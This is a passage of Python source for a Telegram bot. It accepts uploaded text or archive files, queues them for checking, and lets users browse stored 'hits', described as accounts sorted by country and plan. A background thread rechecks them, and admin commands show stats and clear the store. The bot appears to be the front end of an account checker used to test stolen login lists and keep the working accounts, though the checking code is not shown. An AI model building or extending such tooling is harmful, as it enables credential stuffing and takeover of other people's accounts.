            tg_answer_cb(token, cq_id, "📈 Mount stats loaded", show_alert=False)
            tg_edit(token, chat_id, mid, _stats_text(), reply_markup=build_welcome_kb(uid))
        elif data == "clear":
            if not is_admin(uid):
                tg_answer_cb(token, cq_id, "⛔ Admin only", show_alert=True)
                return
            write_hits_store_fresh({})
            tg_answer_cb(token, cq_id, "🧹 Mount hits store cleared!", show_alert=True)
            tg_edit(token, chat_id, mid, "🧹 Mount hits store cleared.", reply_markup=build_welcome_kb(uid))
        else:
            tg_answer_cb(token, cq_id, "✨ Done", show_alert=False)
    except Exception:
        tg_answer_cb(token, cq_id, "⚠️ Action failed temporarily", show_alert=True)
        tg_send(token, chat_id, "⚠️ Action failed temporarily. Try /start or /hits.")

def _process_message(token, msg):
    chat_id = (msg.get("chat") or {}).get("id")
    if not chat_id:
        return
    frm = msg.get("from") or {}
    uid = frm.get("id")
    text = (msg.get("text") or "").strip()

    if text.startswith("/start"):
        tg_send(token, chat_id, build_welcome_text(frm), reply_markup=build_welcome_kb(uid))
    elif text.startswith("/dashboard"):
        tg_send(token, chat_id, _dashboard_text(), reply_markup=build_welcome_kb(uid))
    elif text.startswith("/hits"):
        store = read_hits_store_fresh()
        ids = _ordered_hit_ids(store)
        if not ids:
            tg_send(token, chat_id, "📭 No hits stored in mount yet.", reply_markup=build_welcome_kb(uid))
        else:
            pages = (len(ids) - 1) // 10 + 1
            tg_send(
                token, chat_id,
                f"🎬 <b>Stored Hits ({len(ids)}) — Page 1/{pages}</b>",
                reply_markup=build_hits_kb(ids, 0, 10),
            )
    elif text.startswith("/stats"):
        if not is_admin(uid):
            tg_send(token, chat_id, "⛔ Admin only.")
            return
        tg_send(token, chat_id, _stats_text(), reply_markup=build_welcome_kb(uid))
    elif "document" in msg:
        doc = msg["document"]
        fname = doc.get("file_name") or "upload.txt"
        if not fname.lower().endswith((".txt", ".json", ".zip", ".rar")):
            tg_send(token, chat_id, "⚠️ Send .txt, .json, .zip, or .rar.")
            return
        finfo = tg_api(token, "getFile", {"file_id": doc["file_id"]})
        fpath = (finfo.get("result") or {}).get("file_path")
        if not fpath:
            tg_send(token, chat_id, "❌ Download failed.")
            return
        try:
            dl = HTTP_SESSION.get(f"https://api.telegram.org/file/bot{token}/{fpath}", timeout=(15, 90))
            dl.raise_for_status()
        except Exception:
            tg_send(token, chat_id, "❌ Network error while downloading file.")
            return
        inbox_dest = os.path.join(INBOX_DIR, f"{uuid.uuid4().hex[:8]}_{os.path.basename(fname)}")
        atomic_write_bytes(inbox_dest, dl.content)
        m = tg_send(token, chat_id, f"{random.choice(SPINNER_FRAMES)} <b>Queued</b> <code>{_esc(fname)}</code>...")
        mid = (m.get("result") or {}).get("message_id")
        if mid:
            threading.Thread(target=animate_check_to_inbox, args=(token, chat_id, mid, inbox_dest, fname), daemon=True).start()

def register_commands(token):
    tg_api(token, "setMyCommands", {
        "commands": [
            {"command": "start", "description": "Welcome & mount status"},
            {"command": "dashboard", "description": "Hits by country & plan"},
            {"command": "hits", "description": "Browse stored accounts (10/page)"},
            {"command": "stats", "description": "Mount & bucket stats (Admin)"},
        ]
    })

def run_bot(token):
    ensure_layout()
    start_dashboard_server()
    register_commands(token)
    threading.Thread(target=mount_watcher_loop, args=(token,), daemon=True).start()
    threading.Thread(target=background_hits_rechecker_loop, daemon=True).start()

    offset = 0
    print(f"Render Mount UI active at {MOUNT_PATH} | FQDN={FQDN} | threads={get_threads()}")
    while True:
        res = tg_api(token, "getUpdates", {"offset": offset, "timeout": 30, "allowed_updates": ["message", "callback_query"]}, timeout=45)
        if not res.get("ok"):
            time.sleep(2)
            continue
        for upd in res.get("result") or []:
            offset = upd["update_id"] + 1
            if "message" in upd:
                UI_EXECUTOR.submit(_process_message, token, upd["message"])
            elif "callback_query" in upd:
                UI_EXECUTOR.submit(_process_callback_query, token, upd["callback_query"])

def main():
    token = (os.environ.get("BOT_TOKEN") or "").strip()
    if not token:
        print("BOT_TOKEN is required.")
        return
    run_bot(token)

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\nStopped.")
